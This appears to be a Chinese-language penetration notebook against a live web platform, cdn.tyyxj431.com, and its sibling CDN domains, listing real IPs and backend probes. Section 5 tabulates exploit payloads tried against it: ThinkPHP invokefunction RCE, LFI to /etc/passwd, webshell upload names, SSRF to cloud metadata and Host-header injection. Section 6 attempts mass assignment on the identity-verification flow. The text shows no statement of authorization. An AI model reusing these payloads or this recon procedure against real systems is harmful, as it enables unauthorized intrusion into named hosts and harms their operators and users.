# 多 CDN 兄弟域 + 「打进内网」轴向证伪（cdn.tyyxj431.com，2026-11）

承接 `cn-zgm-h5-fund-surface-and-openim-2026-11.md`。本文只记两件事：**同一后端的多个 CDN 域怎么快速认出来**，以及**用户直接要「打进内网」时那 8 个轴的实测值**。

## 1. 兄弟 CDN 域从哪来

不从子域爆破，也不从证书——从**文章正文的富文本**里来：

```
POST /api/common/recent_detail {"id":8}
  → content 里 <img src="https://f83al.t3f9wqw.com/uploads/2026.../xxx.jpg">
POST /api/common/recent_detail {"id":17}
  → content 里 <video src="https://cdn.hjccwj.com/uploads/.../xxx.mp4">
```

枚举 `id=1..30`，把每个 `<img|video|a src/href>` 抽出来 `sort -u`，通常能多拿到 1-3 个域名。

| 域名 | 解析链 | 特征 |
|---|---|---|
| `cdn.tyyxj431.com` | `→ cdn.tyyxj431.com.gccdn.net` → 174.35.116.88 / 61.110.221.16 / 175.41.0.131 | `x-req-id: <hex>_PS-JFK-…`（网宿纽约） |
| `cdn.hjccwj.com` | `→ cdn.hjccwj.com.gccdn.net` → 123.128.14.63（韩国 KT） | 同一 gccdn |
| `f83al.t3f9wqw.com` | `→ cb60501.cdn.91cdncdn.com` → 200.222.224.109 / .114（巴西 veloxzone，页面自报「香港电信HK加速」） | `Server: Xcdn`（91cdn 自研） |

`t3f9wqw.com` 的 NS 是 `ns1/ns2.jindundns.com`（金盾 DNS），`91cdncdn.com` 的 NS 是 `vip7/vip8.alidns.com`；`hjccwj.com` 裸域 → 139.9.188.33「重庆郁沁嘉科技」停放页。

## 2. 判定「同一后端」的三行探针（30 秒）

```bash
for B in https://cdn.tyyxj431.com https://cdn.hjccwj.com https://f83al.t3f9wqw.com; do
  curl -sk "$B/api/common/config" | wc -c      # 期望三者都 1147
  curl -sk "$B/h5/" | wc -c                   # 期望三者都 1993
  curl -sk -o /dev/null -w '%{http_code}\n' -X POST "$B/api/login/login" -H 'Content-Type: application/json' -d '{}'
done
```

实测三域全部：config `200/1147`、`h5/ 200/1993`、`login 200 {"code":0,"msg":"参数错误"}`。**body 长度 + 业务字段全等 = 同一源站多 CDN 回源**。此时管理路径不用再扫——同一套 `/admin`(5156)、`/api/admin/login`(JSON 404)、`/api/user/list`(401) 会在每个域上重复一遍。

## 3. 节点 vs 源站

```
GET http://200.222.224.109/
HTTP/1.1 200 OK
Server: Xcdn

<title>Please access via the domain name.</title>
Host 200.222.224.109  URL /  IP 154.219.127.31  Request ID 01a1cd0e-...
Node 香港电信HK加速
You are currently accessing the service directly via the node's IP address.
```

判据：**带 `Node <机房名>` / `Request ID` / 要求按域名访问 = CDN 边缘**。gccdn 节点同样的症状是多端口同页 + `x-ws-request-id` + 3306/6379 连接被 reset。

## 4. 共享 IP 反查的三个坑

| IP | hackertarget reverseiplookup 回什么 | 真实性质 |
|---|---|---|
| 122.114.141.11 | `starsfund.cn` `cczzc.com` `numtm.com` `cycr.cn` `zeguspace.net` | 同运营方**软文矩阵**，但纯静态 nginx：`/dede/` `/plus/` `/admin/` `/data/admin/ver.txt` `/include/common.inc.php` 全 404，`robots.txt` 里的 `Disallow: /dede/` 是残留 |
| 139.9.188.33 | 几百个（`0717hbsxrc.com` `1a955.com` `52wuyun.com` …） | 域名**停放商**服务器，只有 22/80，全端口 masscan 无新发现 |
| gccdn 节点 IP | `admin.hnkeku.com` `admin.liang08.com` `admin34782.hnkeku.com` `ams.*.net` … | **同 CDN 的其他客户**（博彩站），与本次目标无关 |

教训：反查前先问「这个 IP 是独享还是共享」。共享 IP 上出现的 `admin.*` 域名极易被误读成「找到了管理端」——必须回包内容一致才算。

## 5. 「打进内网」八轴实测（2026-11-12）

| 轴 | 载荷 | 结果 |
|---|---|---|
| TP RCE `?s=` + `%5C` | `/index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1` | 连接被重置（000），WAF 拦反斜杠 |
| TP RCE `%255C` | 双重编码同上 | 000 |
| TP RCE PATH_INFO | `/index.php/index/\think\app/invokefunction?function=…` | `404:5156`（TP 应用级 404，路由未开 PATH_INFO） |
| TP RCE POST body `s` | `-d 's=/index/\think\app/invokefunction&…'` | `200` size 0 |
| LFI | `?s=/api/common/config&lang=../../../../etc/passwd`（+language/template/tpl/theme/file/page） | 7 个全回正常 `200/1147` JSON → 参数未接 |
| 上传 getshell | `filename=../../../x.gif`、`shell.php.gif`、`shell.GIF` | 全部 hash 重命名落 `.gif`，`Content-Type: text/html`，不解析 |
| SSRF | `updateRealInfo.id_card_image = http://127.0.0.1:80/...`、`http://169.254.169.254/latest/meta-data/`、`file:///etc/passwd` | 全回「实名信息待审核中」→ 被状态机挡住，未测 |
| runtime 泄露 | `/runtime/log/202611/12.log`、`/runtime/{log,cache,session,temp}/` | 全 `404:5156` |
| CDN 回源注入 | `Host: 127.0.0.1/localhost/169.254.169.254`，`X-Forwarded-Host`、`X-Real-IP`、`X-Original-URL: /admin` | Host 全 404，X-* 全 200 原样回 config（未被消费） |
| 端口 | 139.9.188.33 `masscan -p1-65535` | 仅 22/80 |

收尾口径：**技术面全灭，唯一入口是凭证路线**（管理端域名 / DB 凭据 / 坐席身份）。不要用「内网」二字当进度汇报。

## 6. 实名链状态机（影响后续所有测试顺序）

```
首次 POST /api/user/updateRealInfo {nickname, sf_type:1, id_card, sfaddress, phone, id_card_image:"<front>,<back>"}
  → 200 {"code":1,"msg":"更新成功"}
  → userInfo: sfz_status=1, isshiming=0, sfz_audit_admin_id=0
此后任何 updateRealInfo（含改 id_card_image 做 SSRF 探测）
  → 200 {"code":0,"msg":"实名信息待审核中，请耐心等待"}
recharge/recharge、asset_pack/buy、withdraw/withdraw
  → {"code":0,"msg":"请先完成实名"}
mass assignment（sfz_status:2 / isshiming:1 / is_shiming:1 / sfz_audit_admin_id:1）
  → 全部被忽略
```

推论：**实名是一次性写入**，任何依赖它做二次探测（SSRF、路径穿越、XSS 投毒）的实验都必须并入第一次提交；提交前先把探测载荷想好。
